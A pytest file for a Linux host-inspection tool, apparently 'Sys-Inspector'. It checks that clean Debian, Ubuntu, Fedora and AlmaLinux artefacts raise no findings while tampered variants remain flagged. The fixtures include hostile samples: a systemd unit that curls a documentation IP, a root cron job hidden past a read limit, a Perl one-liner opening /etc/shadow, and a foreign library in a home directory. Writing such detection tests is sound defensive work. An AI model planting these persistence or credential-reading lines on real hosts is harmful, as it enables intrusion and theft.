# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-only
# ==============================================================================
# FILE: tests/test_alarme_falso_em_host_limpo.py
# DESCRIPTION: [F-501] Findings that clean Debian, Ubuntu, Fedora and AlmaLinux
#              hosts produced in the lab on 2026-12-22, each one next to the case
#              that must stay a finding; and the renamed utility that a host with
#              many programs of the same size hid.
# AUTHOR: Mario Luz (Sys-Inspector Project)
# ==============================================================================

import os
import shutil
import time

import pytest

from src.collectors import memory_forensics as mf
from src.collectors import persistence as P
from src.collectors.process_security import collect_process_security
from src.detections import utilitario_renomeado
from src.detections import Contexto

COMENTARIO = "# DO NOT EDIT OR REMOVE\n# This file is a simple placeholder\n\n"


def _cron(monkeypatch, tmp_path, texto, nome=".placeholder"):
    """Findings of a cron folder with a single file."""
    arquivo = tmp_path / nome
    arquivo.write_text(texto)
    antigo = time.time() - 10 * 86400
    os.utime(str(arquivo), (antigo, antigo))
    isdir, listdir = os.path.isdir, os.listdir
    monkeypatch.setattr(P.os.path, "isdir", lambda p: p == "/etc/cron.d")
    monkeypatch.setattr(P.os, "listdir", lambda p: [str(arquivo)])
    monkeypatch.setattr(P.os.path, "isfile", lambda p: p == str(arquivo))
    try:
        return [f for f in P._collect_cron() if f.target == str(arquivo)]
    finally:
        monkeypatch.setattr(P.os.path, "isdir", isdir)
        monkeypatch.setattr(P.os, "listdir", listdir)


def test_placeholder_so_com_comentarios_nao_e_achado(monkeypatch, tmp_path):
    assert _cron(monkeypatch, tmp_path, COMENTARIO) == []


@pytest.mark.parametrize("texto", [
    COMENTARIO + "* * * * * root /usr/bin/id\n",
    COMENTARIO + "# x\n" * P.MAX_READ_BYTES + "* * * * * root /usr/bin/id\n",      # past what is read
    ""])
def test_arquivo_oculto_com_conteudo_continua_alto(monkeypatch, tmp_path, texto):
    achados = _cron(monkeypatch, tmp_path, texto)
    assert [f.severity for f in achados] == ["High"]


NETPLAN = "/run/systemd/system/netplan-ovs-cleanup.service"
UNIDADE = "[Service]\nType=oneshot\nExecStart=/usr/sbin/netplan apply --only-ovs-cleanup\n"


@pytest.mark.parametrize("path, texto, dono, gravidade", [
    (NETPLAN, UNIDADE, "netplan.io", None),
    (NETPLAN, UNIDADE + "ExecStartPost=/usr/bin/curl http://192.0.2.1/x\n", "netplan.io", "Medium"),
    (NETPLAN, UNIDADE.replace("cleanup\n", "\\\n x\n"), "netplan.io", "Medium"),
    (NETPLAN, UNIDADE.replace("cleanup\n", "\\\r\n x\r\n"), "netplan.io", "Medium"),
    (NETPLAN, UNIDADE + "#" * P.MAX_READ_BYTES + "\nExecStartPost=/usr/bin/curl http://192.0.2.1/x\n",
     "netplan.io", "Medium"),
    # Invalid bytes grow when encoded back: comparing sizes would hide the cut.
    (NETPLAN, UNIDADE + "#" + "\ufffd" * P.MAX_READ_BYTES, "netplan.io", "Medium"),
    (NETPLAN, "[Service]\n", "netplan.io", "Medium"),
    (NETPLAN, UNIDADE, None, "Medium"),
    ("/etc/systemd/system/netplan-x.service", UNIDADE, "netplan.io", "Medium"),
    ("/run/systemd/system/outra.service", UNIDADE, "netplan.io", "Medium")])
def test_unidade_que_o_netplan_reescreve(monkeypatch, path, texto, dono, gravidade):
    from src.collectors import integrity
    monkeypatch.setattr(integrity, "package_owner", lambda p: dono)
    monkeypatch.setattr(P.os.path, "isdir", lambda p: p == os.path.dirname(path))
    monkeypatch.setattr(P.glob, "glob", lambda p: [path])
    monkeypatch.setattr(P, "_stat_info", lambda p: {"path": p, "mtime": time.time() - 60})
    monkeypatch.setattr(P, "_read_text", lambda p: texto[:P.MAX_READ_BYTES])
    achados = [f.severity for f in P._collect_systemd_units() if f.target == path]
    assert achados == ([gravidade] if gravidade else [])


@pytest.mark.parametrize("exe, cmd, gravidade", [
    ("/usr/bin/perl", "/usr/sbin/dpkg-preconfigure --apt", "Low"),
    ("/usr/bin/perl", "/usr/bin/perl -w /usr/share/debconf/frontend /x", "Low"),
    ("/usr/bin/perl", "perl -e open(F,'/etc/shadow') /usr/share/debconf/frontend", "High"),
    ("/usr/bin/perl", "/usr/bin/perl /usr/bin/local-script", "High"),
    ("/usr/bin/perl", "/usr/bin/perl /tmp/x.pl", "High"),
    ("/tmp/perl", "/usr/share/debconf/frontend", "High"),
    ("/usr/bin/python3", "/usr/share/debconf/frontend", "High")])
def test_script_perl_de_pacote_que_consulta_contas(monkeypatch, exe, cmd, gravidade):
    from src.collectors import integrity
    monkeypatch.setattr(integrity, "package_owner", lambda p: None if "local" in p else "pacote")
    proc = {"cmd": cmd, "exe_path": exe, "uid": 0, "open_files": ["/etc/shadow"]}
    achados = [f for f in collect_process_security({"7": proc}) if f.category == "credentials"]
    assert [f.severity for f in achados] == [gravidade]


def test_cron_cortado_com_bytes_invalidos_continua_alto(monkeypatch, tmp_path):
    """[AUD-250] 4000 invalid bytes read as 4000 characters weigh 12000 when encoded back."""
    arquivo = tmp_path / ".x"
    arquivo.write_bytes(b"#" + b"\xff" * 4000 + b"\n" + b"#\n" * 3000 + b"* * * * * root /usr/bin/id\n")
    texto = P._read_text(str(arquivo))
    assert "/usr/bin/id" not in texto and not P._so_comentarios(texto)


def test_cache_de_bibliotecas_trocado_nao_e_biblioteca(monkeypatch):
    def mapa(perms, caminho):
        return {"start": "1", "end": "2", "perms": perms, "inode": 5, "path": caminho, "size": 1}
    monkeypatch.setattr(mf, "_ler_mapas", lambda pid: [
        mapa("r--p", "/etc/ld.so.cache (deleted)"),
        mapa("r--p", "/home/x/mal.so (deleted)"), mapa("r-xp", "/home/x/mal.so (deleted)")])
    achadas = mf.find_foreign_libraries(42)
    assert [(a["path"], a.get("missing")) for a in achadas] == [("/home/x/mal.so (deleted)", True)]


def test_auxiliar_do_userdbd_pode_ler_o_shadow():
    def achados(exe):
        proc = {"cmd": "systemd-userwor", "exe_path": exe, "uid": 0, "open_files": ["/etc/shadow"]}
        return [f for f in collect_process_security({"791": proc}) if f.category == "credentials"]
    assert achados("/usr/lib/systemd/systemd-userwork") == []
    assert len(achados("/tmp/systemd-userwork")) == 1


def test_utilitario_renomeado_entre_muitos_do_mesmo_tamanho(tmp_path, monkeypatch):
    """FAILS on 2.0.3 when the original is not among the first eight of its size."""
    raiz = str(tmp_path)
    os.makedirs(os.path.join(raiz, "usr/bin"))
    os.makedirs(os.path.join(raiz, "tmp/c"))
    nomes = ["prog%02d" % n for n in range(20)]
    for nome in nomes:
        with open(os.path.join(raiz, "usr/bin", nome), "wb") as arq:
            arq.write(b"\x7fELF" + nome.encode("ascii") * 50)
    listdir = os.listdir
    monkeypatch.setattr(utilitario_renomeado.os, "listdir", lambda p: sorted(listdir(p)))
    shutil.copy(os.path.join(raiz, "usr/bin/prog19"), os.path.join(raiz, "tmp/c/outro"))
    procs = {"50": {"name": "outro", "exe_path": "/tmp/c/outro", "ppid": 1}}
    contexto = Contexto(processos=procs, raiz=raiz)
    assert [f.evidence["original"] for f in utilitario_renomeado.detectar(contexto)] == ["/usr/bin/prog19"]
    # The cost stays bounded: past the ceiling only the first eight are read.
    monkeypatch.setattr(utilitario_renomeado, "MAX_BYTES", 1000)
    assert utilitario_renomeado.detectar(contexto) == []
